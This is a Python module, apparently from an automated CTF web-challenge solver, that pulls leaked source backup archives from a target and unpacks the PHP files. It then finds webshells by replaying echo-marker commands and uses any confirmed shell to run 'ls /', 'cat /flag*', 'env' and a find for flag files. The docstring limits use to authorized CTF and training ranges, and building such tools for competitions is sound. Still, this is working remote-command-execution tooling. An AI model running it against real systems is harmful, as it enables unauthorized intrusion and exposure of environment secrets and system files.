# -*- coding: utf-8 -*-
"""模块: 源码 shell 挖掘 (ShellMineScanner)。

海量假 shell 题(源码备份泄露 → 数千混淆 PHP → 唯一活口)的通用解:
  1. 归档发现: 页面正文点名 www.tar.gz 之类备份名(无 <a> 链接) +
     常见备份名清单 + 正文归档 token 扫描 → 下载按魔数判型解包
  2. 候选提取: shellfilter 粗筛全部 sink 形态(死守卫/注释/覆写只降序)
  3. 动态重放: 对每个 (文件, 方法, 参数) 发 echo 标记, 响应含标记即活
  4. 活口升级: ls / + cat /flag* + env, 全部过 flag 识别
仅用于授权 CTF 比赛 / 教育练习靶场。
"""

from __future__ import annotations

import io
import os
import tarfile
import tempfile
import threading
import zipfile
from concurrent.futures import ThreadPoolExecutor
from typing import Dict, List, Optional, Tuple
from urllib.parse import urljoin

import requests

from ..ctx import Ctx
from ..shellfilter import (archive_kind, archive_tokens,
                           extract_shell_candidates)

MAX_ARCHIVE_BYTES = 80 * 1024 * 1024
MAX_FILES = 4000
MAX_FILE_BYTES = 512 * 1024
REPLAY_BUDGET = 20000           # 动态重放请求上限(海量题全量打, 布局探测已省半)
ESCALATE_CMDS = ["ls /", "cat /flag /flag.txt /f1ag 2>/dev/null",
                 "cat /f* 2>/dev/null", "env", "find / -maxdepth 2 -name *flag* 2>/dev/null"]


class ShellMineScanner:
    name = "shellmine"
    label = "源码shell挖掘"

    def __init__(self, ctx: Ctx):
        self.ctx = ctx
        self.log = ctx.log
        self.cfg = ctx.cfg
        self._mark = "sm" + os.urandom(4).hex()[:6]     # 页噪不撞的标记
        self._hit = False
        self._layout = "both"

    # ---------- 入口 ----------
    def run(self) -> None:
        home = self.ctx.cached(self.cfg.url)
        text = (home.text if home is not None else "") or ""
        tokens = archive_tokens(text)
        if not tokens:
            self.log.detail("页面未发现备份归档线索")
            return
        for name in tokens:
            if self.ctx.stopped:
                return
            files = self._fetch_archive(name)
            if not files:
                continue
            self._mine(files)

    # ---------- 归档下载解包 ----------
    def _fetch_archive(self, name: str) -> Dict[str, str]:
        url = urljoin(self.cfg.url, name)
        try:
            r = self.ctx.get(url)
        except requests.RequestException:
            return {}
        if r is None or r.status_code != 200 or len(r.content or b"") < 64:
            return {}
        data = r.content
        if len(data) > MAX_ARCHIVE_BYTES:
            return {}
        kind = archive_kind(data)
        if not kind:
            return {}
        self.log.info(f"下载备份归档: {name} ({kind}, {len(data)//1024}KB)")
        try:
            files = self._extract(kind, data)
        except Exception as e:                      # 解包异常按无收获处理
            self.log.detail(f"解包失败 {name}: {e}")
            return {}
        php = {p: c for p, c in files.items()
               if p.lower().endswith((".php", ".phtml"))}
        self.log.info(f"归档展开: {len(files)} 文件, PHP {len(php)} 个")
        # 非源码文件也喂 flag 识别(备份里直接躺 flag 的情况)
        for p, c in files.items():
            if len(c) <= 65536:
                self.ctx.feed(c, f"{name}!{p}")
        return php

    def _extract(self, kind: str, data: bytes) -> Dict[str, str]:
        out: Dict[str, str] = {}
        if kind == "zip":
            with zipfile.ZipFile(io.BytesIO(data)) as z:
                for zi in z.infolist():
                    if zi.is_dir() or len(out) >= MAX_FILES:
                        continue
                    p = self._safe_name(zi.filename)
                    if not p:
                        continue
                    with z.open(zi) as fh:
                        out[p] = fh.read(MAX_FILE_BYTES).decode(
                            "utf-8", "replace")
        else:
            with tarfile.open(fileobj=io.BytesIO(data)) as t:
                for ti in t.getmembers()[:MAX_FILES]:
                    if not ti.isfile():
                        continue
                    p = self._safe_name(ti.name)
                    if not p:
                        continue
                    fh = t.extractfile(ti)
                    if fh is None:
                        continue
                    out[p] = fh.read(MAX_FILE_BYTES).decode("utf-8", "replace")
        return out

    @staticmethod
    def _safe_name(name: str) -> str:
        """防路径穿越: 只留相对纯路径, 拒绝盘符/..。"""
        name = name.replace("\\", "/")
        if not name or ":" in name.split("/")[0]:
            return ""
        parts = [p for p in name.split("/") if p not in ("", ".", "..")]
        return "/".join(parts) if parts else ""

    # ---------- 候选提取与重放 ----------
    @staticmethod
    def _url_candidates(rel: str) -> List[str]:
        """归档相对路径 + 剥目录后的根路径: 部署时归档常解到 web 根
        (src/x.php 打包目录 ≠ 线上路径), 两个候选都试。"""
        base = rel.rsplit("/", 1)[-1]
        if base != rel:
            return [base, rel]
        return [rel]

    def _detect_layout(self, sample_rel: str) -> None:
        """探测归档解包层: basename 命中→只打根路径, 否则试归档相对路径。

        海量题动辄数万候选, 双路径等于双倍请求量; 先花一两个请求定层。
        """
        self._layout = "both"
        base = sample_rel.rsplit("/", 1)[-1]
        if base == sample_rel:
            self._layout = "base"
            return
        try:
            r = self.ctx.get(urljoin(self.cfg.url, base))
            if r is not None and r.status_code == 200:
                self._layout = "base"
                self.log.detail("归档解包层: web 根(basename)")
                return
            r = self.ctx.get(urljoin(self.cfg.url, sample_rel))
            if r is not None and r.status_code == 200:
                self._layout = "rel"
                self.log.detail("归档解包层: 归档相对路径")
        except requests.RequestException:
            pass

    def _mine(self, php_files: Dict[str, str]) -> None:
        cands: List[Tuple[str, str, str, int]] = []   # (relpath, method, param, score)
        for rel, src in php_files.items():
            for c in extract_shell_candidates(src):
                cands.append((rel, c.method, c.param, c.score))
        cands.sort(key=lambda x: -x[3])
        self.log.info(f"shell 候选 {len(cands)} 个(静态分排序), 开始动态验证")
        self._detect_layout(next(iter(php_files)))
        segs_for = {
            "base": lambda rel: [rel.rsplit("/", 1)[-1]],
            "rel": lambda rel: [rel],
        }.get(self._layout)
        if segs_for is None:
            segs_for = self._url_candidates
        total = min(len(cands), REPLAY_BUDGET)
        lock = threading.Lock()
        progress = [0]

        def job(cand):
            rel, method, param, _ = cand
            if self.ctx.stopped:
                return
            for seg in segs_for(rel):
                url = urljoin(self.cfg.url, seg)
                try:
                    if method == "GET":
                        r = self.ctx.get(url, params={param: f"echo {self._mark}"})
                    else:
                        r = self.ctx.post(url, data={param: f"echo {self._mark}"})
                except requests.RequestException:
                    continue
                if r is not None and self._mark in (r.text or ""):
                    self._confirmed(url, method, param)
                    return
            with lock:
                progress[0] += 1
                if progress[0] % 500 == 0:
                    self.log.info(f"shell 验证进度: {progress[0]}/{total}")

        with ThreadPoolExecutor(max_workers=self.cfg.threads) as ex:
            list(ex.map(job, cands[:REPLAY_BUDGET]))

    def _confirmed(self, url: str, method: str, param: str) -> None:
        self._hit = True
        self.ctx.add_finding(
            self.label, "rce",
            f"源码备份活 shell: {method} {url} 参数 {param}",
            payload=f"echo {self._mark}", key=f"{self.label}:{url}:{param}")
        self.log.ok(f"活 shell 确认: {method} {url} {param}")
        for cmd in ESCALATE_CMDS:
            if self.ctx.stopped:
                return
            try:
                if method == "GET":
                    r = self.ctx.get(url, params={param: cmd})
                else:
                    r = self.ctx.post(url, data={param: cmd})
            except requests.RequestException:
                continue
            if r is not None:
                self.ctx.feed(r.text or "", f"shell {url} {cmd}")
